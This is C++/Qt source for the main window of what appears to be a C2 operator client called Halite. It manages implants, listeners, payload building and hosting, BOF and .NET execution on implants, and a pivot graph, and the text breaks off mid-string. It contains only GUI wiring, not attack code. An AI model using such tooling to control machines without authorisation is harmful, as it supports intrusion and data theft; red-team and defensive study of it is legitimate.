#include "mainwindow.h"
#include "palette.h"
#include "uicommon.h"
#include "uifmt.h"
#include "windowframe.h"

#include "filesbrowser.h"
#include "downloadsviewer.h"
#include "graphview.h"
#include "hostingdialog.h"
#include "listenerdialog.h"
#include "payloadgenerator.h"
#include "processtree.h"
#include "screenshotsviewer.h"

#include <QApplication>
#include <QAction>
#include <QClipboard>
#include <QColor>
#include <QComboBox>
#include <QDateTime>
#include <QDialog>
#include <QDialogButtonBox>
#include <QCheckBox>
#include <QFile>
#include <QFileDialog>
#include <QFont>
#include <QFontMetrics>
#include <QFileInfo>
#include <QFormLayout>
#include <QHash>
#include <QHBoxLayout>
#include <QHeaderView>
#include <QIcon>
#include <QLabel>
#include <QLayout>
#include <QLineEdit>
#include <QJsonArray>
#include <QJsonDocument>
#include <QJsonValue>
#include <QContextMenuEvent>
#include <QKeyEvent>
#include <QMenu>
#include <QMenuBar>
#include <QMouseEvent>
#include <QPlainTextEdit>
#include <QPoint>
#include <QPushButton>
#include <QSize>
#include <QScrollBar>
#include <QScreen>
#include <QSpinBox>
#include <QSplitter>
#include <QStatusBar>
#include <QTabBar>
#include <QTabWidget>
#include <QTableWidget>
#include <QTableWidgetItem>
#include <QTimer>
#include <QVariant>
#include <QToolButton>
#include <QVBoxLayout>
#include <QWidget>

MainWindow::MainWindow(QWidget *parent)
    : QMainWindow(parent)
{
    setWindowTitle(QStringLiteral("Halite operator client"));
    buildUi();
    applyWindowFrame(this);

    m_agentRefreshTimer.setSingleShot(true);
    m_agentRefreshTimer.setInterval(400);
    connect(&m_agentRefreshTimer, &QTimer::timeout, this, &MainWindow::refreshAgents);

    // Single-shot clear for the left-anchored transient status message
    // (showStatusMessage); a re-shown message simply restarts it.
    m_statusClearTimer.setSingleShot(true);
    connect(&m_statusClearTimer, &QTimer::timeout, this, [this]() {
        m_statusMessageText.clear();
        m_statusMessage->setText(QString());
        m_statusMessage->setToolTip(QString());
    });

    m_taskRefreshTimer.setSingleShot(true);
    m_taskRefreshTimer.setInterval(250);
    connect(&m_taskRefreshTimer, &QTimer::timeout, this, [this]() {
        if (!m_selectedAgentId.isEmpty()) {
            m_api.listAgentTasks(m_selectedAgentId, 100);
        }
    });

    m_listenerRefreshTimer.setSingleShot(true);
    m_listenerRefreshTimer.setInterval(400);
    connect(&m_listenerRefreshTimer, &QTimer::timeout, this, &MainWindow::refreshListeners);

    m_payloadRefreshTimer.setSingleShot(true);
    m_payloadRefreshTimer.setInterval(400);
    connect(&m_payloadRefreshTimer, &QTimer::timeout, this, &MainWindow::refreshPayloads);

    m_bofRefreshTimer.setSingleShot(true);
    m_bofRefreshTimer.setInterval(400);
    connect(&m_bofRefreshTimer, &QTimer::timeout, this, &MainWindow::refreshBofs);

    m_dotnetRefreshTimer.setSingleShot(true);
    m_dotnetRefreshTimer.setInterval(400);
    connect(&m_dotnetRefreshTimer, &QTimer::timeout, this, &MainWindow::refreshDotnets);

    // The "Last seen" column counts seconds since each implant's last
    // check-in, so it ticks every second independent of server traffic.
    m_seenAgeTimer.setInterval(1000);
    connect(&m_seenAgeTimer, &QTimer::timeout, this, &MainWindow::updateAgentsSeenAges);
    m_seenAgeTimer.start();

    connect(m_refreshButton, &QPushButton::clicked, this, &MainWindow::refreshAgents);
    connect(m_deleteButton, &QPushButton::clicked, this, &MainWindow::deleteAgent);
    connect(m_commandEdit, &QLineEdit::returnPressed, this, &MainWindow::runCommand);
    connect(m_refreshListenersButton, &QPushButton::clicked, this,
            &MainWindow::refreshListeners);
    connect(m_addListenerButton, &QPushButton::clicked, this, &MainWindow::addListener);
    connect(m_editListenerButton, &QPushButton::clicked, this, &MainWindow::editListener);
    connect(m_toggleListenerButton, &QPushButton::clicked, this, &MainWindow::toggleListener);
    connect(m_listenerPayloadButton, &QPushButton::clicked, this,
            [this]() { generatePayload(selectedListenerId()); });
    connect(m_deleteListenerButton, &QPushButton::clicked, this, &MainWindow::deleteListener);
    connect(m_refreshPayloadsButton, &QPushButton::clicked, this,
            &MainWindow::refreshPayloads);
    connect(m_generatePayloadButton, &QPushButton::clicked, this,
            [this]() { generatePayload(QString()); });
    connect(m_hostingButton, &QPushButton::clicked, this, &MainWindow::configureHosting);
    connect(m_downloadPayloadButton, &QPushButton::clicked, this,
            &MainWindow::downloadPayload);
    connect(m_deletePayloadButton, &QPushButton::clicked, this, &MainWindow::deletePayload);
    connect(m_refreshBofsButton, &QPushButton::clicked, this, &MainWindow::refreshBofs);
    connect(m_uploadBofButton, &QPushButton::clicked, this, &MainWindow::uploadBof);
    connect(m_refreshDotnetsButton, &QPushButton::clicked, this,
            &MainWindow::refreshDotnets);
    connect(m_uploadDotnetButton, &QPushButton::clicked, this,
            &MainWindow::uploadDotnet);
    connect(m_agentsTable, &QTableWidget::currentCellChanged, this,
            &MainWindow::onAgentRowChanged);
    // Right-click quick actions on the agents table (process tree, file
    // browser, sleep) — Cobalt Strike style.
    m_agentsTable->setContextMenuPolicy(Qt::CustomContextMenu);
    connect(m_agentsTable, &QTableWidget::customContextMenuRequested, this,
            &MainWindow::showAgentsMenu);
    // Graph tab: a node click drives the same selection as a table row, a
    // double-click opens that implant's console, right-click gets the same
    // quick actions (plus Open console / Copy id).
    connect(m_graphView, &GraphView::agentClicked, this,
            &MainWindow::onGraphAgentSelected);
    connect(m_graphView, &GraphView::agentDoubleClicked, this,
            &MainWindow::onGraphAgentOpen);
    connect(m_graphView, &GraphView::agentContextMenu, this,
            &MainWindow::onGraphAgentMenu);
    // Delete key on the agents table mirrors the "Delete agent" button,
    // confirmation box included. Key events land on the viewport (the
    // table's focus widget), so the filter watches it rather than the table.
    m_agentsTable->viewport()->installEventFilter(this);
    connect(m_tasksTable, &QTableWidget::currentCellChanged, this,
            &MainWindow::onTaskRowChanged);
    connect(m_listenersTable, &QTableWidget::currentCellChanged, this,
            &MainWindow::onListenerRowChanged);
    connect(m_payloadsTable, &QTableWidget::currentCellChanged, this,
            &MainWindow::onPayloadRowChanged);
    connect(m_bofsTable, &QTableWidget::currentCellChanged, this,
            &MainWindow::onBofRowChanged);
    connect(m_dotnetsTable, &QTableWidget::currentCellChanged, this,
            &MainWindow::onDotnetRowChanged);

    connect(&m_api, &ApiClient::agentsReceived, this, &MainWindow::onAgentsReceived);
    connect(&m_api, &ApiClient::agentReceived, this, &MainWindow::onAgentDetail);
    connect(&m_api, &ApiClient::sessionReceived, this, &MainWindow::onAgentSession);
    connect(&m_api, &ApiClient::apiError, this, &MainWindow::onApiError);
    connect(&m_api, &ApiClient::taskCreated, this, [this](const QJsonObject &task) {
        // Console-dispatched commands are echoed as they are typed; skip the
        // generic line for them.
        if (!matchConsoleDispatch(task, false)) {
            appendAgentLog(task.value(QStringLiteral("agent_id")).toString(),
                          QStringLiteral("task %1 (%2) created")
                              .arg(QString::number(task.value(QStringLiteral("id")).toDouble(),
                                                    'f', 0))
                              .arg(task.value(QStringLiteral("type")).toString()),
                          kLogDebug);
        }
        if (task.value(QStringLiteral("agent_id")).toString() == m_selectedAgentId) {
            scheduleTaskRefresh();
        }
    });
    connect(&m_api, &ApiClient::loopCreated, this, [this](const QJsonObject &loop) {
        // `timeloop` creation confirmation. The first iteration is already
        // enqueued server-side; its own task events render beacon-style.
        const QString agentId = loop.value(QStringLiteral("agent_id")).toString();
        const QString summary =
            taskArgsSummary(loop.value(QStringLiteral("args")).toObject());
        const double intervalSec = loop.value(QStringLiteral("interval_sec")).toDouble();
        appendAgentLog(agentId,
                       QStringLiteral("timeloop #%1 started: %2 x%3 %4 — %5")
                           .arg(QString::number(loop.value(QStringLiteral("id")).toDouble(),
                                                'f', 0))
                           .arg(loop.value(QStringLiteral("type")).toString())
                           .arg(QString::number(loop.value(QStringLiteral("count")).toDouble(),
                                                'f', 0))
                           .arg(intervalSec > 0
                                    ? QStringLiteral("every %1s")
                                          .arg(QString::number(intervalSec, 'f', 0))
                                    : QStringLiteral("(burst)"))
                           .arg(summary.isEmpty() ? QStringLiteral("(no args)")
                                                  : summary),
                       kLogDebug);
    });
    connect(&m_api, &ApiClient::loopsReceived, this, [this](const QJsonArray &loops) {
        // `timeloop list`: the fetch is agent-scoped, but the rows carry
        // their own agent_id, so they render into the right console
        // buffers either way (grouped: one buffered write per implant).
        QString lastAgent;
        QString text;
        for (const QJsonValue &value : loops) {
            const QJsonObject loop = value.toObject();
            const QString loopAgent =
                loop.value(QStringLiteral("agent_id")).toString();
            if (!text.isEmpty() && loopAgent != lastAgent) {
                appendAgentLog(lastAgent, text.trimmed());
                text.clear();
            }
            lastAgent = loopAgent;
            const QString summary =
                taskArgsSummary(loop.value(QStringLiteral("args")).toObject());
            const double intervalSec =
                loop.value(QStringLiteral("interval_sec")).toDouble();
            text += QStringLiteral("#%1 %2  %3/%4  %5 %6  (%7)\n")
                        .arg(QString::number(loop.value(QStringLiteral("id")).toDouble(),
                                             'f', 0))
                        .arg(loop.value(QStringLiteral("status")).toString())
                        .arg(QString::number(loop.value(QStringLiteral("iteration")).toDouble(),
                                             'f', 0))
                        .arg(QString::number(loop.value(QStringLiteral("count")).toDouble(),
                                             'f', 0))
                        .arg(loop.value(QStringLiteral("type")).toString())
                        .arg(summary)
                        .arg(intervalSec > 0
                                 ? QStringLiteral("every %1s")
                                       .arg(QString::number(intervalSec, 'f', 0))
                                 : QStringLiteral("burst"));
        }
        if (!text.trimmed().isEmpty()) {
            appendAgentLog(lastAgent, text.trimmed());
        } else if (loops.isEmpty()) {
            appendAgentLog(m_selectedAgentId, QStringLiteral("(no loops)"));
        }
    });
    connect(&m_api, &ApiClient::loopDeleted, this, [this](qint64 loopId) {
        // `timeloop stop` confirmation. Iterations already enqueued are
        // ordinary task rows by now and still run.
        appendAgentLog(m_selectedAgentId,
                       QStringLiteral("timeloop #%1 stopped "
                                      "(queued iterations still run)")
                           .arg(QString::number(loopId, 'f', 0)));
    });
    connect(&m_api, &ApiClient::taskDetailReceived, this,
            [this](const QJsonObject &task, const QJsonValue &result) {
                showTaskResult(task, result, false);
            });
    connect(&m_api, &ApiClient::agentTasksReceived, this,
            [this](const QString &agentId, const QJsonArray &tasks) {
                if (agentId == m_selectedAgentId) {
                    populateTasksTable(tasks);
                }
            });
    connect(&m_api, &ApiClient::screenshotsReceived, this,
            [this](const QString &agentId, const QJsonArray &shots) {
                // Per-agent: the gallery caches under the owning implant
                // and only rebuilds the view when it is the one on screen.
                m_screenshotsViewer->setShots(agentId, shots);
            });
    connect(&m_api, &ApiClient::downloadsReceived, this,
            [this](const QString &agentId, const QJsonArray &downloads) {
                // Per-agent, same as the screenshot gallery: the list
                // caches under the owning implant and only rebuilds the
                // view when it is the one on screen.
                m_downloadsViewer->setDownloads(agentId, downloads);
            });
    connect(&m_api, &ApiClient::fileSaved, this, [this](const QString &path) {
        notifySavedFile(path, QStringLiteral("saved %1").arg(path));
    });
    connect(&m_api, &ApiClient::agentUpdated, this, [this](const QJsonObject &agent) {
        appendAgentLog(agent.value(QStringLiteral("id")).toString(),
                       QStringLiteral("agent updated"));
        scheduleAgentRefresh();
    });
    connect(&m_api, &ApiClient::agentDeleted, this, [this](const QString &agentId) {
        // Lifecycle note goes to the general log; the implant's own log
        // dies with it. Operator-facing confirmation at the default Info
        // level — the ws agent_deleted echo says the same thing at Debug
        // (redundant telemetry), so the originating client's two
        // notifications never double the visible line.
        appendConsole(QStringLiteral("agent deleted: %1").arg(agentId));
        cleanupAgentDeletion(agentId);
    });
    connect(&m_api, &ApiClient::listenersReceived, this, &MainWindow::onListenersReceived);
    connect(&m_api, &ApiClient::listenerCreated, this, [this](const QJsonObject &listener) {
        appendConsole(QStringLiteral("listener created: %1 (%2)")
                          .arg(listener.value(QStringLiteral("name")).toString(),
                               listener.value(QStringLiteral("id")).toString()));
        scheduleListenerRefresh();
    });
    connect(&m_api, &ApiClient::listenerUpdated, this, [this](const QJsonObject &listener) {
        appendConsole(QStringLiteral("listener updated: %1 (%2)")
                          .arg(listener.value(QStringLiteral("name")).toString(),
                               listener.value(QStringLiteral("id")).toString()));
        scheduleListenerRefresh();
    });
    connect(&m_api, &ApiClient::listenerDeleted, this, [this](const QString &listenerId) {
        // Same level split as the agent deletion above: Info confirmation
        // here, the ws listener_deleted echo at Debug.
        appendConsole(QStringLiteral("listener deleted: %1").arg(listenerId));
        cleanupListenerDeletion(listenerId);
    });
    connect(&m_api, &ApiClient::payloadsReceived, this, &MainWindow::onPayloadsReceived);
    connect(&m_api, &ApiClient::payloadGenerated,
            [this](const QJsonObject &payload) {
                appendConsole(
                    QStringLiteral("payload %1 building — the agent record appears "
                                   "when an implant first checks in with it")
                        .arg(QString::number(payload.value(QStringLiteral("id")).toDouble(),
                                              'f', 0)));
                schedulePayloadRefresh();
            });
    connect(&m_api, &ApiClient::payloadDeleted, this, [this](qint64 payloadId) {
        appendConsole(QStringLiteral("payload %1 deleted").arg(payloadId));
        schedulePayloadRefresh();
    });
    connect(&m_api, &ApiClient::payloadDownloaded, this, [this](const QString &path) {
        notifySavedFile(path, QStringLiteral("payload saved to %1").arg(path));
    });
    connect(&m_api, &ApiClient::bofsReceived, this, &MainWindow::onBofsReceived);
    connect(&m_api, &ApiClient::bofInfoReceived, this, &MainWindow::onBofInfoReceived);
    connect(&m_api, &ApiClient::bofUploaded, this, [this](const QJsonObject &bof) {
        appendConsole(QStringLiteral("bof uploaded: %1 (%2 bytes, sha256 %3)")
                          .arg(bof.value(QStringLiteral("name")).toString())
                          .arg(QString::number(bof.value(QStringLiteral("size")).toDouble(),
                                               'f', 0))
                          .arg(bof.value(QStringLiteral("sha256")).toString()));
        scheduleBofRefresh();
    });
    connect(&m_api, &ApiClient::bofDeleted, this, [this](qint64 bofId) {
        appendConsole(QStringLiteral("bof %1 deleted").arg(bofId));
        scheduleBofRefresh();
    });
    connect(&m_api, &ApiClient::dotnetsReceived, this, &MainWindow::onDotnetsReceived);
    connect(&m_api, &ApiClient::dotnetInfoReceived, this, &MainWindow::onDotnetInfoReceived);
    connect(&m_api, &ApiClient::dotnetUploaded, this, [this](const QJsonObject &dotnet) {
        const QString version = dotnet.value(QStringLiteral("dotnet_version")).toString();
        appendConsole(QStringLiteral("dotnet uploaded: %1 (%2, %3 bytes, sha256 %4)")
                          .arg(dotnet.value(QStringLiteral("name")).toString())
                          .arg(version.isEmpty() ? QStringLiteral("version N/A")
                                                 : QStringLiteral("version %1").arg(version))
                          .arg(QString::number(dotnet.value(QStringLiteral("size")).toDouble(),
                                               'f', 0))
                          .arg(dotnet.value(QStringLiteral("sha256")).toString()));
        scheduleDotnetRefresh();
    });
    connect(&m_api, &ApiClient::dotnetDeleted, this, [this](qint64 dotnetId) {
        appendConsole(QStringLiteral("dotnet %1 deleted").arg(dotnetId));
        scheduleDotnetRefresh();
    });
    connect(&m_api, &ApiClient::hostingReceived, this, &MainWindow::onHostingUpdated);

    connect(&m_api, &ApiClient::eventsReceived, this, &MainWindow::onEventsReceived);

    connect(&m_ws, &WsClient::connectionStatus, this,
            [this](const QString &text) {
                // Connection state is a server-facing event too: it lands
                // in the Event log tab (the status-bar label's colour is
                // driven by connectionChanged below).
                appendEventLog(
                    QDateTime::currentDateTime().toString(QStringLiteral("HH:mm:ss")),
                    QStringLiteral("system"), QStringLiteral("connection"),
                    QString(), text);
            });
    connect(&m_ws, &WsClient::connectionChanged, this,
            &MainWindow::updateConnectionState);
    connect(&m_ws, &WsClient::eventReceived, this, &MainWindow::onWsEvent);

    appendConsole(QStringLiteral("ready — the login dialog connects the client"));
}

// One tab-page frame (plan §3.5): a bare widget with the zero-margin
// VBox every page in the main strip uses — the visible panel framing
// comes from QSS on the page's object name, the layout only stacks the
// page's contents. *page* receives the new widget; the returned layout
// fills it. Only the main-strip pages share this frame: the bottom
// strip's console page is an HBox row and consolePane carries its own
// margins.
static QVBoxLayout *beginTabPage(QWidget *&page)
{
    page = new QWidget;
    auto *layout = new QVBoxLayout(page);
    layout->setContentsMargins(0, 0, 0, 0);
    return layout;
}

void MainWindow::buildUi()
{
    // The menu bar (File/Edit/View) lives above the central widget; the
    // View menu's tab toggles are registered as the tabs are built below.
    buildMenuBar();

    auto *central = new QWidget(this);
    auto *root = new QVBoxLayout(central);

    // ---- tab area: the agents list is the first tab (it used to be a
    // bottom pane; the old "Agent" detail tab it replaced only repeated
    // what the agent rows already show), followed by Jobs, Listeners and
    // Payloads.
    m_rightTabs = new QTabWidget;
    m_rightTabs->setObjectName(QStringLiteral("rightTabs"));

    // ---- Agents tab: the implant list with its Refresh/Delete buttons.
    // Detach works like every other tab (drag off the bar or right-click).
    auto *agentsLayout = beginTabPage(m_agentsPane);
    m_agentsPane->setObjectName(QStringLiteral("agentsPane"));

    auto *agentButtons = new QHBoxLayout;
    m_refreshButton = new QPushButton(QStringLiteral("Refresh"));
    m_deleteButton = new QPushButton(QStringLiteral("Delete agent"));
    agentButtons->addWidget(m_refreshButton);
    agentButtons->addWidget(m_deleteButton);
    agentButtons->addStretch(1);
    agentsLayout->addLayout(agentButtons);

    m_agentsTable = makeDataTable({QStringLiteral("ID"), QStringLiteral("Name"),
                                   QStringLiteral("Status"),
                                   QStringLiteral("Hostname"),
                                   QStringLiteral("User"), QStringLiteral("Elevated"),
                                   QStringLiteral("IP"),
                                   QStringLiteral("Listener"),
                                   QStringLiteral("Process"),
                                   QStringLiteral("PID"),
                                   QStringLiteral("Last seen"),
                                   QStringLiteral("Last seen date"),
                                   QStringLiteral("Sleep"),
                                   QStringLiteral("Pending"),
                                   QStringLiteral("Via")},
                                  /*sortable=*/true);
    m_agentsTable->setObjectName(QStringLiteral("agentsTable"));
    // Default sort: by ID, ascending. populate() toggles sorting off/on
    // around each refresh, and re-enabling with an indicator set re-sorts
    // by that column — so the ID sort survives refreshes, and once the
    // operator clicks another header their choice takes over the same way.
    m_agentsTable->horizontalHeader()->setSortIndicator(
        0, Qt::AscendingOrder);
    // The counter column ticks every second; the date column is its
    // absolute counterpart. Tooltips say so where the operator looks.
    m_agentsTable->horizontalHeaderItem(5)->setToolTip(
        QStringLiteral("whether the implant runs in an elevated context — "
                       "token integrity High/System (same definition as the "
                       "graph's privileged badge); elevated rows get a muted "
                       "pink wash"));
    m_agentsTable->horizontalHeaderItem(9)->setToolTip(
        QStringLiteral("the implant's process id on its host — from the "
                       "identity record the implant reports at check-in"));
    m_agentsTable->horizontalHeaderItem(10)->setToolTip(
        QStringLiteral("seconds since this implant last checked in — counts up live"));
    m_agentsTable->horizontalHeaderItem(11)->setToolTip(
        QStringLiteral("absolute date/time of the last check-in (local time)"));
    m_agentsTable->horizontalHeaderItem(14)->setToolTip(
        QStringLiteral("beacon->beacon pivot: the parent implant whose "
                       "listener relayed this one's first check-in "
                       "(\"-\" = direct connection)"));
    // The ID cell doubles as the beacon-badge column (standard vs.
    // privileged computer icon): fix the icon size and widen the column
    // so the 16-hex-char id still fits beside the icon without eliding.
    m_agentsTable->setIconSize(QSize(16, 16));
    m_agentsTable->setColumnWidth(0, 116);
    agentsLayout->addWidget(m_agentsTable);

    m_rightTabs->addTab(m_agentsPane, QStringLiteral("Agents"));

    // ---- Event log tab: the server's own log — beacon check-ins and
    // connections, task lifecycle, listener/payload changes, operator
    // logins, the client's connection state. Deliberately separate from
    // the bottom console (which shows the SELECTED implant's log).
    auto *eventLogLayout = beginTabPage(m_eventLogPane);
    m_eventLogPane->setObjectName(QStringLiteral("eventLogPane"));

    auto *eventLogButtons = new QHBoxLayout;
    eventLogButtons->addWidget(new QLabel(QStringLiteral("Show")));
    m_eventFilterBox = new QComboBox;
    m_eventFilterBox->setObjectName(QStringLiteral("eventFilter"));
    m_eventFilterBox->setToolTip(QStringLiteral(
        "Filter the event log by category.\n"
        "Beacons: check-ins/connections · Tasks: queued/dispatched/complete\n"
        "Listeners · Payloads · Auth: operator logins · System: connection state"));
    // Data = the category key stored on each buffered entry; the empty
    // key means "everything".
    m_eventFilterBox->addItem(QStringLiteral("All events"), QString());
    m_eventFilterBox->addItem(QStringLiteral("Beacons"), QStringLiteral("beacons"));
    m_eventFilterBox->addItem(QStringLiteral("Tasks"), QStringLiteral("tasks"));
    m_eventFilterBox->addItem(QStringLiteral("Listeners"), QStringLiteral("listeners"));
    m_eventFilterBox->addItem(QStringLiteral("Payloads"), QStringLiteral("payloads"));
    m_eventFilterBox->addItem(QStringLiteral("Auth"), QStringLiteral("auth"));
    m_eventFilterBox->addItem(QStringLiteral("System"), QStringLiteral("system"));
    connect(m_eventFilterBox, QOverload<int>::of(&QComboBox::currentIndexChanged),
            this, [this](int) { renderEventLog(); });
    eventLogButtons->addWidget(m_eventFilterBox);
    eventLogButtons->addStretch(1);
    m_clearEventLogButton = new QPushButton(QStringLiteral("Clear"));
    m_clearEventLogButton->setToolTip(QStringLiteral(
        "Drop every buffered event (history fetched from the server is gone too)"));
    connect(m_clearEventLogButton, &QPushButton::clicked, this,
            &MainWindow::clearEventLog);
    eventLogButtons->addWidget(m_clearEventLogButton);
    eventLogLayout->addLayout(eventLogButtons);

    m_eventLogTable = makeDataTable({QStringLiteral("Time"),
                                     QStringLiteral("Event"),
                                     QStringLiteral("Agent"),
                                     QStringLiteral("Details")});
    m_eventLogTable->setObjectName(QStringLiteral("eventLogTable"));
    m_eventLogTable->setColumnWidth(0, 80);  // Time
    m_eventLogTable->setColumnWidth(1, 150); // Event
    m_eventLogTable->setColumnWidth(2, 220); // Agent
    eventLogLayout->addWidget(m_eventLogTable);

    m_rightTabs->addTab(m_eventLogPane, QStringLiteral("Event log"));

    // ---- Jobs tab: the task queue. Every command (typed or scripted)
    // becomes a task with a lifecycle — queued -> dispatched ->
    // done/failed — and this table is its history for the selected
    // implant. Click a row to see the structured result.
    QWidget *jobsTab = nullptr;
    auto *jobsLayout = beginTabPage(jobsTab);

    m_tasksTable = makeDataTable({QStringLiteral("ID"), QStringLiteral("Type"),
                                  QStringLiteral("Status"),
                                  QStringLiteral("Created"),
                                  QStringLiteral("Completed")});
    m_tasksTable->setObjectName(QStringLiteral("tasksTable"));
    jobsLayout->addWidget(m_tasksTable);

    m_rightTabs->addTab(jobsTab, QStringLiteral("Jobs"));

    // ---- Listeners tab: callback endpoints and their live sockets
    QWidget *listenersTab = nullptr;
    auto *listenersLayout = beginTabPage(listenersTab);

    auto *listenerButtons = new QHBoxLayout;
    m_refreshListenersButton = new QPushButton(QStringLiteral("Refresh"));
    m_addListenerButton = new QPushButton(QStringLiteral("Add listener..."));
    m_editListenerButton = new QPushButton(QStringLiteral("Edit..."));
    m_toggleListenerButton = new QPushButton(QStringLiteral("Disable"));
    m_listenerPayloadButton = new QPushButton(QStringLiteral("Generate payload..."));
    m_deleteListenerButton = new QPushButton(QStringLiteral("Delete listener"));
    listenerButtons->addWidget(m_refreshListenersButton);
    listenerButtons->addWidget(m_addListenerButton);
    listenerButtons->addWidget(m_editListenerButton);
    listenerButtons->addWidget(m_toggleListenerButton);
    listenerButtons->addWidget(m_listenerPayloadButton);
    listenerButtons->addStretch(1);
    listenerButtons->addWidget(m_deleteListenerButton);
    listenersLayout->addLayout(listenerButtons);

    m_listenersTable = makeDataTable({QStringLiteral("Name"),
                                      QStringLiteral("Host"),
                                      QStringLiteral("Port"),
                                      QStringLiteral("Kind"),
                                      QStringLiteral("Domain"),
                                      QStringLiteral("Sleep"),
                                      QStringLiteral("Jitter"),
                                      QStringLiteral("Enabled"),
                                      QStringLiteral("Socket"),
                                      QStringLiteral("Agents"),
                                      QStringLiteral("Payloads"),
                                      QStringLiteral("Created")});
    listenersLayout->addWidget(m_listenersTable);

    m_rightTabs->addTab(listenersTab, QStringLiteral("Listeners"));

    // ---- Payloads tab: build queue
    QWidget *payloadsTab = nullptr;
    auto *payloadsLayout = beginTabPage(payloadsTab);

    auto *payloadButtons = new QHBoxLayout;
    m_refreshPayloadsButton = new QPushButton(QStringLiteral("Refresh"));
    m_generatePayloadButton = new QPushButton(QStringLiteral("Generate payload..."));
    m_hostingButton = new QPushButton(QStringLiteral("Payload hosting..."));
    m_downloadPayloadButton = new QPushButton(QStringLiteral("Download"));
    m_deletePayloadButton = new QPushButton(QStringLiteral("Delete"));
    payloadButtons->addWidget(m_refreshPayloadsButton);
    payloadButtons->addWidget(m_generatePayloadButton);
    payloadButtons->addWidget(m_hostingButton);
    // At-a-glance hosting state (off / on with the endpoint / bind
    // error); the full URL with a payload id rides the context menu's
    // "Copy hosting URL".
    m_hostingStatusLabel = new QLabel;
    payloadButtons->addWidget(m_hostingStatusLabel);
    payloadButtons->addStretch(1);
    payloadButtons->addWidget(m_downloadPayloadButton);
    payloadButtons->addWidget(m_deletePayloadButton);
    payloadsLayout->addLayout(payloadButtons);

    m_payloadsTable = makeDataTable({QStringLiteral("ID"), QStringLiteral("Listener"),
                                     QStringLiteral("Agent"),
                                     QStringLiteral("Artifact"),
                                     QStringLiteral("Arch"),
                                     QStringLiteral("Host"),
                                     QStringLiteral("Kill date"),
                                     QStringLiteral("Status"),
                                     QStringLiteral("Size"),
                                     QStringLiteral("Created")});
    // Right-click quick actions on the payloads table — "Show full
    // details" opens the record's complete build config (sleep mask /
    // technique, transport, kill date, build log, ...).
    m_payloadsTable->setContextMenuPolicy(Qt::CustomContextMenu);
    connect(m_payloadsTable, &QTableWidget::customContextMenuRequested, this,
            &MainWindow::showPayloadsMenu);
    payloadsLayout->addWidget(m_payloadsTable);

    m_rightTabs->addTab(payloadsTab, QStringLiteral("Payloads"));

    // ---- BOFs tab: stored COFF objects (docs/protocol.md "BOFs"). Upload
    // here; right-click a row for Info / Delete / Run on implant. The
    // command bar also accepts `bof <name-or-id>` — both ride the same task
    // path, so the output lands in the console like any other command.
    QWidget *bofsTab = nullptr;
    auto *bofsLayout = beginTabPage(bofsTab);

    auto *bofButtons = new QHBoxLayout;
    m_refreshBofsButton = new QPushButton(QStringLiteral("Refresh"));
    m_uploadBofButton = new QPushButton(QStringLiteral("Upload..."));
    bofButtons->addWidget(m_refreshBofsButton);
    bofButtons->addWidget(m_uploadBofButton);
    bofButtons->addStretch(1);
    bofsLayout->addLayout(bofButtons);

    m_bofsTable = makeDataTable({QStringLiteral("ID"), QStringLiteral("Name"),
                                 QStringLiteral("SHA256"),
                                 QStringLiteral("Size"),
                                 QStringLiteral("Created")});
    m_bofsTable->setContextMenuPolicy(Qt::CustomContextMenu);
    connect(m_bofsTable, &QTableWidget::customContextMenuRequested, this,
            &MainWindow::showBofsMenu);
    bofsLayout->addWidget(m_bofsTable);

    m_rightTabs->addTab(bofsTab, QStringLiteral("BOFs"));

    // ---- Dotnet tab: stored .NET executables (docs/protocol.md "Dotnet").
    // Upload here; right-click a row for Info / Delete / Run on implant.
    // The command bar also accepts `dotnet inline|subproc
    // <name[@version]-or-id>` — the mode is explicit everywhere (inline =
    // .NET Framework hosting in the implant, subproc = a spawned process).
    QWidget *dotnetsTab = nullptr;
    auto *dotnetsLayout = beginTabPage(dotnetsTab);

    auto *dotnetButtons = new QHBoxLayout;
    m_refreshDotnetsButton = new QPushButton(QStringLiteral("Refresh"));
    m_uploadDotnetButton = new QPushButton(QStringLiteral("Upload..."));
    dotnetButtons->addWidget(m_refreshDotnetsButton);
    dotnetButtons->addWidget(m_uploadDotnetButton);
    dotnetButtons->addStretch(1);
    dotnetsLayout->addLayout(dotnetButtons);

    m_dotnetsTable = makeDataTable({QStringLiteral("ID"), QStringLiteral("Name"),
                                    QStringLiteral("SHA256"),
                                    QStringLiteral("Size"),
                                    QStringLiteral("Created"),
                                    QStringLiteral(".net version")});
    m_dotnetsTable->setContextMenuPolicy(Qt::CustomContextMenu);
    connect(m_dotnetsTable, &QTableWidget::customContextMenuRequested, this,
            &MainWindow::showDotnetsMenu);
    dotnetsLayout->addWidget(m_dotnetsTable);

    m_rightTabs->addTab(dotnetsTab, QStringLiteral("Dotnet"));

    // ---- Graph tab: the session visualization graph (Cobalt Strike pivot
    // graph style). One node per implant (cyan = active, red dashed =
    // killed), hexagonal nodes for the C2 listeners (egress points), grey
    // edges agent->listener, pink edges parent->child for beacon->beacon
    // pivot chains (parent_agent_id). Layered right-to-left layout: the
    // listener column sits at the far right, root agents next to it,
    // chained agents fan outward to the left by depth. Detach works like
    // every other tab.
    auto *graphLayout = beginTabPage(m_graphPane);
    m_graphPane->setObjectName(QStringLiteral("graphPane"));

    auto *graphButtons = new QHBoxLayout;
    auto *graphRefreshButton = new QPushButton(QStringLiteral("Refresh"));
    graphRefreshButton->setToolTip(
        QStringLiteral("Re-fetch the agent and listener lists for the graph"));
    auto *graphResetButton = new QPushButton(QStringLiteral("Reset view"));
    graphResetButton->setToolTip(
        QStringLiteral("Fit the whole graph into the view (Ctrl+0)"));
    connect(graphRefreshButton, &QPushButton::clicked, this, [this]() {
        refreshAgents();
        refreshListeners();
    });
    connect(graphResetButton, &QPushButton::clicked, m_graphView,
            &GraphView::resetView);
    auto *graphHint = new QLabel(QStringLiteral(
        "drag node = move · drag canvas = pan · wheel / Ctrl+±0 = zoom · "
        "click = select · double-click = console · right-click = actions"));
    graphHint->setObjectName(QStringLiteral("graphHint"));
    graphButtons->addWidget(graphRefreshButton);
    graphButtons->addWidget(graphResetButton);
    graphButtons->addWidget(graphHint);
    graphButtons->addStretch(1);
    graphLayout->addLayout(graphButtons);

    m_graphView = new GraphView;
    m_graphView->setObjectName(QStringLiteral("graphView"));
    m_graphView->setToolTip(QStringLiteral(
        "Session graph\n"
        "Rectangles: implants — cyan border = active, red dashed = killed, "
        "gold shield = High/System integrity (privileged)\n"
        "Hexagons: C2 listeners (egress points), kind and port underneath\n"
        "Grey edges: agent -> listener (C2 egress)\n"
        "Pink edges: beacon->beacon pivot chains (parent -> child)\n"
        "Drag a node to rearrange it (the next structural change re-lays "
        "the graph out); drag the canvas to pan\n"
